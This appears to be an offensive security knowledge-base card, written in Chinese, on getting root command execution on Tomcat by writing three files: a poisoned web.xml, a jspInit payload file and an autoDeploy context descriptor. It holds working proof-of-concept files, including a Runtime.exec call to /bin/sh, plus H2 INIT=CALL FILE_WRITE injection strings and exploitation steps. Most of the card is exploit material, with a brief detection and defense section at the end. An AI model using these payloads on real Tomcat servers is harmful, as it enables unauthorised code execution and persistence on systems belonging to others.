---
id: web-java-component-tomcat-autodeploy-context-descriptor-webxml-jspinit-implant
title: Tomcat autoDeploy 上下文描述符植入：三文件写入（投毒 WEB-INF/web.xml 的 jsp-file + WEB-INF/x.env 的 jspInit + conf/Catalina/localhost/z.xml 的 Context docBase）→ autoDeploy 扫描部署新上下文 → 部署期 jspInit 执行，无触发请求
type: scenario
domain: web
path: web/java/component/tomcat
technique: tomcat-autodeploy-context-descriptor-jspinit-implant
tags:
- java
- tomcat
- component
- autodeploy
- context-descriptor
- web-xml
- jsp-file
- jspinit
- load-on-startup
- file-write
- persistence
- rce
cve: []
severity: high
confidence: medium
status: draft
created: '2026-12-25'
updated: '2026-12-25'
url: /docs/web/java/component/tomcat/web-java-component-tomcat-autodeploy-context-descriptor-webxml-jspinit-implant/
draft: false
kb_aliases:
- autoDeploy 上下文描述符植入
- conf/Catalina/localhost 描述符
- Context docBase 部署
- web.xml jsp-file jspInit
- load-on-startup jspInit
- Tomcat 无触发请求 RCE
- 三文件植入
- 任意文件写 Tomcat 持久化
- HostConfig deployDescriptor
- jspInit 声明块
---

## 一句话结论

拿到任意文件写之后，不写 JSP 也能 RCE：向 `conf/Catalina/localhost/<name>.xml` 写一个 `<Context docBase="…/webapps/webroot"/>` 描述符，同时投毒 `WEB-INF/web.xml`（`<jsp-file>/WEB-INF/x.env</jsp-file>` + `<load-on-startup>1</load-on-startup>`）与 `WEB-INF/x.env`（`jspInit()` 声明块）。Tomcat 出厂默认 `autoDeploy` 约 10 秒扫一次 `conf/Catalina/localhost/*.xml`，发现新描述符即部署上下文；部署时 Jasper 预编译 jsp-file，`load-on-startup` 让 servlet 在部署期初始化，`jspInit` 执行 → 命令执行。全程不重启、无触发请求；纯净容器实测约 3 秒开始部署、约 43 秒完成，同一秒落盘 uid=0(root)。

## 原理

- **autoDeploy 扫描**：`HostConfig.deployDescriptors` 遍历 `conf/Catalina/<host>/*.xml`（`file.toLowerCase(Locale.ENGLISH).endsWith(".xml")`），对每个描述符 `deployDescriptor`（`log.info("hostConfig.deployDescriptor", …)`）→ Digester 解析 `<Context>` → 部署对应 docBase。
- **部署期执行**：`ContextConfig.convertJsp` 对 `<servlet><jsp-file>` 把 servlet 类设为 `org.apache.jasper.servlet.JspServlet`；`<load-on-startup>` 使 servlet 在部署期初始化，Jasper 把 jsp-file 指向的文件当 JSP 编译，`jspInit()` 执行。**不需要 url-pattern / servlet-mapping**，也不需要任何请求。
- **三个文件**：
  1. `webapps/webroot/WEB-INF/web.xml`：`<servlet><servlet-name>xs</servlet-name><jsp-file>/WEB-INF/x.env</jsp-file><load-on-startup>1</load-on-startup></servlet>`；
  2. `webapps/webroot/WEB-INF/x.env`：`<%! public void jspInit() { try { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","<命令>"}).waitFor(); } catch (Throwable t) {} } %>`；
  3. `conf/Catalina/localhost/z.xml`：`<Context docBase="…/webapps/webroot" />`。
- **为什么需要描述符**：若应用由 Tomcat 管理（放在 `webapps/` 或由 `conf/Catalina/localhost/` 描述符部署），改 `WEB-INF/web.xml` 就会触发 `StandardContext.reload`；但官方 ops 镜像把 `/webroot` 直接写在 `server.xml` 里、`appBase="none"`，该应用不受 Tomcat 部署管理，web.xml 变化没有监听者。写一个描述符把同一目录以新 Context 形式部署，就绕开了这个例外。
- **时间线**（纯净出厂容器，RestartCount=0，期间无触发请求，两次独立运行一致）：三次写入后约 3 秒 `HostConfig.deployDescriptor` 开始部署；日志记 42,562 ms，约 43 秒后部署完成；同一秒输出文件落地 uid=0(root)。
- **可复用性**：技术本身不依赖具体应用——任何「任意文件写（任意路径/后缀）+ Tomcat 默认 autoDeploy」的组合都可用；只要应用进程对 `conf/Catalina/localhost` 与 `WEB-INF` 有写权限（官方镜像以 root 运行）。
- **`--no-desc` 变体**：只植入 web.xml + x.env 不写描述符，等目标重启/重部署时执行。
- **证据口径**：本卡链条来自公开复现记录（含实测时间线与输出），原文作者本机只在修复版上反转三处拦截后验证了出口 A（数据连接层），附件层与类实例化出口未在本机复跑。

## 触发条件

- 有任意路径任意后缀的文件写原语（本场景为 H2 `INIT=CALL FILE_WRITE`）。
- Tomcat 默认 `autoDeploy=true`（出厂默认开启）；应用进程对 `conf/Catalina/localhost/`、`webapps/webroot/WEB-INF/` 可写。
- Tomcat 以应用权限（官方镜像 root）运行；目标 Linux（命令经 `/bin/sh`）。
- 应用部署在 `webapps/webroot`（或描述符 docBase 指向的目录）。

## 利用步骤

1. 用任意文件写写入 `webapps/webroot/WEB-INF/web.xml`（投毒描述符）。
2. 写入 `webapps/webroot/WEB-INF/x.env`（jspInit 声明块，命令固化）。
3. 写入 `conf/Catalina/localhost/z.xml`（`<Context docBase="…/webapps/webroot" />`）。
4. 等待 autoDeploy（约 10s 扫描一次）：`HostConfig.deployDescriptor` → 部署 → Jasper 预编译 → `jspInit` 执行。
5. 回读 `webroot` 下的输出文件确认（命令把输出重定向到 `webroot/pwn.txt` 之类）。
6. 大文件写入用 hex 分块 `X'…'||/*q*/X'…'`。

## PoC

```xml
<!-- 1) webapps/webroot/WEB-INF/web.xml -->
<web-app xmlns="http://xmlns.jcp.org/xml/ns/javaee" version="3.1">
  <servlet>
    <servlet-name>xs</servlet-name>
    <jsp-file>/WEB-INF/x.env</jsp-file>
    <load-on-startup>1</load-on-startup>
  </servlet>
</web-app>
```

```jsp
<!-- 2) webapps/webroot/WEB-INF/x.env -->
<%! public void jspInit() {
  try { Runtime.getRuntime().exec(new String[]{"/bin/sh","-c","(id; hostname) > /usr/local/tomcat/webapps/webroot/pwn.txt 2>&1"}).waitFor(); }
  catch (Throwable t) {}
} %>
```

```xml
<!-- 3) conf/Catalina/localhost/z.xml -->
<Context docBase="/usr/local/tomcat/webapps/webroot" />
```

```text
# 三次写入均由 FILE_WRITE 完成，例如（hex 分块省略）
x;INIT=CALL FILE_WRITE(X'<web.xml hex>', '/usr/local/tomcat/webapps/webroot/WEB-INF/web.xml')--
x;INIT=CALL FILE_WRITE(X'<x.env hex>',   '/usr/local/tomcat/webapps/webroot/WEB-INF/x.env')--
x;INIT=CALL FILE_WRITE(X'<z.xml hex>',   '/usr/local/tomcat/conf/Catalina/localhost/z.xml')--

# 日志预期
hostConfig.deployDescriptor: /usr/local/tomcat/conf/Catalina/localhost/z.xml
# 中文 locale：搜索「部署描述符」
```

## 变体与关联

- **受管应用路线**：若应用由 Tomcat 管理，不需要描述符——只写 `WEB-INF/web.xml` + `x.env` 就触发 reload 并执行 jspInit，见 [[web-java-component-reportserver-reuse-attachment-webxml-jspinit-reload-rce]]。
- **既有 Tomcat 卡**：[[web-java-component-tomcat-webxml-overwrite-jsp-file-webshell]]（覆盖 web.xml + jsp-file + load-on-startup，走 url-pattern 请求触发）、[[web-java-component-tomcat-war-listener-contextinitialized-deploy-rce]]（WAR 部署期 listener）、[[web-java-component-tomcat-host-manager-unc-appbase-smb-war-autodeploy]]（host-manager 改 appBase 指向 UNC 自动部署 WAR）。本卡差异：用「任意文件写」直接落描述符 + 毒 web.xml + jspInit，无管理口、无触发请求。
- **同源入口**：[[web-java-component-reportserver-reuse-pack-tplpath-empty-h2-init-filewrite-jsp-rce]]、[[web-java-component-h2-init-call-file-write-arbitrary-write-hex-chunk]]。

## 检测与防御

- 主机侧：`conf/Catalina/localhost/` 下出现非业务方创建的描述符；`WEB-INF/web.xml` 出现或变化（本体可能不带）；`WEB-INF/x.env`、`WEB-INF` 下内容含 `jspInit` 的 `.env`/`.txt`；`webroot` 下出现回读文件。
- 日志：`HostConfig.deployDescriptor`（中文 locale：「部署描述符」）、`StandardContext.reload`（「已开始重新加载」）、`JSP-Monitor`、`The connection has been intercepted.`（若走 H2）。
- 防御：对 `conf/Catalina/localhost` 与 `WEB-INF` 做文件完整性监控（新描述符、新 web.xml 即告警）；应用以非 root 最小权限运行、对 Tomcat 配置目录只读；限制出网；把「任意文件写」按能力边界治理。
- 处置：删除描述符（Tomcat 数秒内自动卸载该上下文）、删除 `WEB-INF/web.xml` 与 `x.env`、检查是否还有别的落盘物；重启后复核未再生。
